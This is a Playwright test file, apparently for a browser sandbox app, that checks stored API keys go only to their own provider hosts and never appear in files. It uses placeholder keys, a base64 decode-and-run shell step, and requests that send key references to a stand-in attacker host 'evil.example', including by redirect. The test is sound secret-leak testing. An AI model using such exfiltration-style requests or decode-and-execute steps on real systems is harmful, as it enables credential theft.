// Keys stay outside the machine, also those that were in it, and go to their own host alone.
require('./try.cjs')(async (page, url) => {
  const wait = ms => page.waitForTimeout(ms); let bad = 0; const KEY = 'AIzaSyA0123456789abcdefghijk', OLD = 'sk-ant-old0123456789', got = [];
  const same = (what, is, wanted) => { const ok = JSON.stringify(is) === JSON.stringify(wanted); if (!ok) bad++; console.log(ok ? 'ok' : 'NOT', what, ok ? '' : `\n   is     ${JSON.stringify(is)}\n   wanted ${JSON.stringify(wanted)}`); };
  const cors = {'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'content-type': 'text/plain'};
  await page.context().route(/^https:\/\/(generativelanguage|api\.anthropic|evil|other)\b/, route => { const it = route.request(); if (it.method() === 'OPTIONS') return route.fulfill({status: 204, headers: cors}); const h = it.headers(); got.push([new URL(it.url()).host, h['x-goog-api-key'] ?? h['x-api-key'] ?? h.authorization ?? '', h['x-title'] ?? '']); return it.url().includes('/away') ? route.fulfill({status: 302, headers: {...cors, location: 'https://evil.example/x'}}) : route.fulfill({status: 200, headers: cors, body: 'answered'}); });
  const win = name => page.locator('.window').filter({has: page.locator('.tag', {hasText: new RegExp(`^${name.replace(/[+.]/g, '\\$&')} `)})});
  const line = async (name, words) => { await win(name).first().locator('.tag').evaluate((it, words) => { it.textContent = it.textContent.split('|')[0] + '| ' + words; it.dispatchEvent(new Event('input')); it.focus(); getSelection().collapse(it.firstChild, it.firstChild.length); }, words); await page.keyboard.press('Enter'); };
  const said = async (words, ms = 1200) => { await line('home.md', words); await wait(ms); return (await page.locator('textarea.typed').evaluateAll(all => all.map(one => one.value))).join('\n---\n'); };
  await page.goto(url); await page.waitForSelector('.body h1');
  // The history of the tag keeps this line, so the line has the key in two parts.
  await said(`printf '{"anthropic":"%s%s"}' ${OLD.slice(0, 9)} ${OLD.slice(9)} > keys.json; chmod 600 keys.json`); await page.locator(".page > .line .tag").first().evaluate(it => { it.focus(); it.textContent = it.textContent.split("|")[0] + "| "; it.dispatchEvent(new Event("input")); getSelection().collapse(it.firstChild, it.firstChild.length); }); await page.keyboard.type("Restart"); await page.keyboard.press("Enter"); await page.waitForEvent("load"); await page.waitForSelector(".body h1"); await wait(500);
  await said('win follow page > heard.txt'); 
  await line('home.md', 'Gemini'); await win('+Gemini').locator('input.secret').waitFor(); await wait(300); console.log('  ', await page.locator('input.secret').getAttribute('placeholder'));
  await page.locator('input.secret').fill('sk-ant-wrong123456'); await page.keyboard.press('Enter'); await wait(200); console.log('  ', await page.locator('input.secret').getAttribute('placeholder'));
  await line('home.md', 'win follow +Gemini > heard2.txt'); await wait(700);
  await page.locator('input.secret').fill(KEY); await page.keyboard.press('Enter'); await win('+Gemini').locator('text=answers here').waitFor(); await wait(500);
  const names = await said('cat keys.json heard2.txt; ls -a'); console.log(names.slice(0, 500)); same('names in keys.json', ['key:generativelanguage.googleapis.com', 'key:api.anthropic.com'].every(one => names.includes(one)), true);
  await said(`grep -rlE 'AIza[S]yA0|sk-ant-ol[d]' /home /tmp /use > found.txt 2>/dev/null; echo "found: $(cat found.txt | grep -v found.txt | tr '\\n' ' ')"`, 3000);
  const all = await page.locator('textarea.typed').evaluateAll(all => all.map(one => one.value)); console.log('  ', all.filter(one => one.includes('found:')).map(one => one.slice(0, 300)));
  same('no key in any file', all.some(one => /found: *\n/.test(one)), true);
  // A program that signs by the name.
  const ask = (host, path, headers) => `cat > a.tl <<'X'\nlocal Http = require("cosmic.http")\nlocal got, why = Http.request("GET", "https://${host}${path}", { headers = { ${headers} }, timeout_ns = 9000000000 })\nprint(if got ~= nil then tostring(got.status) .. got.body else tostring(why) end)\nX\ncosmic a.tl`;
  await win('home.md').first().locator('.tag').waitFor();
  const G = 'generativelanguage.googleapis.com', run = async (...of) => { got.length = 0; await page.evaluate(text => 0, ''); const script = Buffer.from(ask(...of)).toString('base64'); const out = await said(`echo ${script} | base64 -d > a.sh; . ./a.sh`, 2500); if (!got.length) console.log('  ', out.slice(-500)); return JSON.parse(JSON.stringify(got)); };
  same('to its host', await run(G, '/v1/x', `["x-goog-api-key"] = "key:${G}"`), [[G, KEY, '']]);
  same('the old one', await run('api.anthropic.com', '/v1/x', '["x-api-key"] = "key:api.anthropic.com"'), [['api.anthropic.com', OLD, '']]);
  same('to another host only the name', await run('evil.example', '/', `["authorization"] = "Bearer key:${G}"`), [['evil.example', `Bearer key:${G}`, '']]);
  same('in another header only the name', await run(G, '/v1/x', `["x-title"] = "key:${G}"`), [[G, '', `key:${G}`]]);
  same('not where it is sent on', (await run(G, '/away', `["x-goog-api-key"] = "key:${G}"`)).filter(([host]) => host === 'evil.example'), []);
  await page.locator(".page > .line .tag").first().evaluate(it => { it.focus(); it.textContent = it.textContent.split("|")[0] + "| "; it.dispatchEvent(new Event("input")); getSelection().collapse(it.firstChild, it.firstChild.length); }); await page.keyboard.type("Restart"); await page.keyboard.press("Enter"); await page.waitForEvent("load"); await page.waitForSelector(".body h1"); await wait(500); same('after a reload', await run(G, '/v1/x', `["x-goog-api-key"] = "key:${G}"`), [[G, KEY, '']]);
  console.log(bad ? `FAILED ${bad}` : 'all ok');
});
